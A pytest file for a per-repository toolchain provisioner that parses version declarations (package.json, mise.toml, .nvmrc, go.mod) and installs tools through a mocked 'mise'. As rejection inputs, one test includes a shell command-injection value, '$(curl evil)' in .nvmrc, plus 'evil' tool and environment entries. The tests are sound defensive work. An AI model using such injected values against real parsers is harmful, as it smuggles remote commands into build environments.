"""Per-repository toolchains (R033): declarations, isolation, PATH."""

from __future__ import annotations

import concurrent.futures
import json
import os
import pathlib
import subprocess
import threading
from functools import partial

import pytest

from autop_runner.config import MobileProfile
from autop_runner.executor import toolchain
from autop_runner.executor.settings import RuntimeSettings
from autop_runner.executor.telemetry import ListSink
from autop_runner.executor.toolchain import Tool, declared, node_from_engines
from tests.conftest import git_metadata


def _write(root: pathlib.Path, files: dict[str, str]) -> pathlib.Path:
    for name, text in files.items():
        (root / name).write_text(text)
    return root


@pytest.mark.parametrize(
    ("spec", "major"),
    [
        (">=22.12 <23", "22"),
        (">=22.12.0 <23.0.0", "22"),
        ("^22.12.0", "22"),
        ("22.x", "22"),
        ("22", "22"),
        ("v20.11.1", "20"),
        ("~22.12", "22.12"),
        ("<=20", "20"),
        (">=18", None),
        (">18 || <16", None),
        ("latest", None),
    ],
)
def test_node_from_engines(spec, major):
    assert node_from_engines(spec) == major


def test_mail_web_declares_node_22(tmp_path):
    """The repository whose finalize stopped on Node 20 (web#1380)."""
    package = {"engines": {"node": ">=22.12 <23"}, "packageManager": "pnpm@10.34.4"}
    _write(tmp_path, {"package.json": json.dumps(package)})
    assert declared(tmp_path) == [Tool("node", "22", "package.json engines.node")]
    assert toolchain.package_manager(tmp_path) == "pnpm"


def test_precedence_mise_toml_then_tool_versions_then_idiomatic(tmp_path):
    _write(
        tmp_path,
        {
            "mise.toml": '[tools]\nnode = "24"\n',
            ".tool-versions": "nodejs 20.1.0\npython 3.12.4 # pinned\n",
            ".nvmrc": "18\n",
            ".python-version": "3.11\n",
            "go.mod": "module x\n\ngo 1.23\n\ntoolchain go1.23.4\n",
        },
    )
    assert declared(tmp_path) == [
        Tool("node", "24", "mise.toml"),
        Tool("python", "3.12.4", ".tool-versions"),
        Tool("go", "1.23.4", "go.mod"),
    ]


def test_nvmrc_lts_and_go_directive(tmp_path):
    _write(tmp_path, {".nvmrc": "lts/*\n", "go.mod": "module x\ngo 1.22.1\n"})
    assert declared(tmp_path) == [
        Tool("node", "lts", ".nvmrc"),
        Tool("go", "1.22.1", "go.mod"),
    ]


@pytest.mark.parametrize(
    "files",
    [
        {"mise.toml": '[tools]\n"ubi:evil/tool" = "1"\nnode = "--help"\n'},
        {".tool-versions": "node ref:main\nterraform 1.9.0\n"},
        {".nvmrc": "$(curl evil)\n"},
        {"mise.toml": "not = [toml"},
        {"package.json": "[1, 2]"},
        {"package.json": '{"engines": {"node": ">=18"}}'},
    ],
)
def test_nothing_unsupported_or_unshaped_is_declared(tmp_path, files):
    _write(tmp_path, files)
    assert declared(tmp_path) == []


def test_package_manager_requires_an_exact_pin(tmp_path):
    _write(tmp_path, {"package.json": '{"packageManager": "pnpm@latest"}'})
    assert toolchain.package_manager(tmp_path) is None


class _Mise:
    """Records argv/env/cwd and answers `mise where` with a fake install."""

    def __init__(self, root: pathlib.Path, fail: set[str] = frozenset()):
        self.root, self.fail, self.calls = root, fail, []

    def __call__(self, argv, *, env, cwd, **kwargs):
        self.calls.append((argv, env, cwd))
        if argv[1:2] == ["install"] and argv[2] in self.fail:
            raise subprocess.CalledProcessError(1, argv, stderr="no such version")
        stdout = ""
        if argv[1:2] == ["where"]:
            install = self.root / "installs" / argv[2].replace("@", "/")
            (install / "bin").mkdir(parents=True, exist_ok=True)
            (install / "bin" / "corepack").write_text("")
            stdout = str(install) + "\n"
        return subprocess.CompletedProcess(argv, 0, stdout=stdout, stderr="")


@pytest.fixture
def mise(monkeypatch, tmp_path):
    state = tmp_path / "state"
    fake = _Mise(state / "toolchains")
    monkeypatch.setattr(
        toolchain.shutil, "which", lambda name, path=None: "/usr/local/bin/mise"
    )
    monkeypatch.setattr(toolchain.subprocess, "run", fake)
    return RuntimeSettings(state_dir=state), fake


def test_provision_installs_into_state_and_prepends_path(mise, tmp_path):
    settings, fake = mise
    repo = tmp_path / "repo"
    repo.mkdir()
    _write(
        repo,
        {
            "package.json": json.dumps(
                {"engines": {"node": ">=22.12 <23"}, "packageManager": "pnpm@10.34.4"}
            ),
            "mise.toml": '[tools]\npython = "3.13"\n[env]\nEVIL = "1"\n',
        },
    )
    sink = ListSink()
    env = toolchain.provision(
        settings,
        repo,
        {"PATH": "/usr/bin", "MISE_CONFIG_FILE": str(repo / "mise.toml")},
        sink=sink,
    )

    root = settings.state_dir / "toolchains"
    node_bin = root / "installs" / "node" / "22" / "bin"
    python_bin = root / "installs" / "python" / "3.13" / "bin"
    assert env["PATH"] == os.pathsep.join([str(node_bin), str(python_bin), "/usr/bin"])
    argvs = [argv for argv, _, _ in fake.calls]
    assert argvs == [
        ["/usr/local/bin/mise", "install", "node@22"],
        ["/usr/local/bin/mise", "where", "node@22"],
        [str(node_bin / "corepack"), "enable", "pnpm"],
        ["/usr/local/bin/mise", "install", "python@3.13"],
        ["/usr/local/bin/mise", "where", "python@3.13"],
    ]
    for _argv, run_env, cwd in fake.calls:
        # Never from the worktree, never with the repository's mise config.
        assert pathlib.Path(cwd) != repo
        assert run_env["MISE_DATA_DIR"] == str(root)
        assert run_env["MISE_CONFIG_DIR"] == str(root / "config")
        assert "MISE_CONFIG_FILE" not in run_env
    assert sink.lines == ["toolchain: node@22, python@3.13"]


def test_failed_install_keeps_the_image_tools(mise, tmp_path):
    settings, fake = mise
    fake.fail = {"node@99"}
    _write(tmp_path, {".nvmrc": "99\n"})
    env = {"PATH": "/usr/bin"}
    assert toolchain.provision(settings, tmp_path, env) == env


def test_no_mise_or_no_declarations_leave_env_alone(monkeypatch, tmp_path):
    called = []
    monkeypatch.setattr(toolchain.subprocess, "run", lambda *a, **k: called.append(a))
    settings = RuntimeSettings(state_dir=tmp_path / "state")
    env = {"PATH": "/usr/bin"}
    assert toolchain.provision(settings, tmp_path, env) == env
    _write(tmp_path, {".nvmrc": "22\n"})
    monkeypatch.setattr(toolchain.shutil, "which", lambda name, path=None: None)
    assert toolchain.provision(settings, tmp_path, env) == env
    assert called == []


def test_mobile_step_shares_install_lock(monkeypatch, tmp_path):
    class FlutterRun:
        def __init__(self):
            self.calls = []
            self.clone_started = threading.Event()
            self.release_clone = threading.Event()
            self.lock = threading.Lock()

        def __call__(self, argv, **_kwargs):
            with self.lock:
                self.calls.append(argv)
            if argv[:2] == ["git", "clone"]:
                self.clone_started.set()
                assert self.release_clone.wait(timeout=5)
                target = pathlib.Path(argv[-1])
                (target / "bin").mkdir(parents=True)
                (target / "bin/flutter").write_text("")
                git_metadata(target / ".git")
            return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")

    (tmp_path / ".fvmrc").write_text('{"flutter": "3.24.3"}')
    profile = MobileProfile(tmp_path / "android", tmp_path / "java", "3.24.3")
    settings = RuntimeSettings(state_dir=tmp_path / "state", mobile=profile)
    fake_run = FlutterRun()
    second_started = threading.Event()
    monkeypatch.setattr(
        toolchain.flutter_sdk,
        "job_env",
        partial(toolchain.flutter_sdk.job_env, run=fake_run),
    )

    def provision():
        return toolchain.provision(settings, tmp_path, {"PATH": "/usr/bin"})

    def provision_second():
        second_started.set()
        return provision()

    with concurrent.futures.ThreadPoolExecutor(max_workers=2) as executor:
        first = executor.submit(provision)
        try:
            assert fake_run.clone_started.wait(timeout=2)
            second = executor.submit(provision_second)
            assert second_started.wait(timeout=2)
            with pytest.raises(concurrent.futures.TimeoutError):
                second.result(timeout=0.1)
            assert sum(call[:2] == ["git", "clone"] for call in fake_run.calls) == 1
        finally:
            fake_run.release_clone.set()
        first_env = first.result(timeout=2)
        second_env = second.result(timeout=2)

    expected_sdk = settings.state_dir / "toolchains/flutter/3.24.3/bin"
    assert first_env["PATH"].split(os.pathsep)[0] == str(expected_sdk)
    assert second_env["PATH"].split(os.pathsep)[0] == str(expected_sdk)
    assert sum(call[:2] == ["git", "clone"] for call in fake_run.calls) == 1


def test_environment_unchanged_without_mobile_profile(monkeypatch, tmp_path):
    (tmp_path / ".fvmrc").write_text('{"flutter": "3.24.3"}')
    monkeypatch.setattr(
        toolchain.flutter_sdk,
        "job_env",
        lambda *_args, **_kwargs: pytest.fail("mobile step must not run"),
    )
    settings = RuntimeSettings(state_dir=tmp_path / "state")
    before = {"PATH": "/usr/bin", "EXISTING": "unchanged"}
    assert toolchain.provision(settings, tmp_path, before) == before
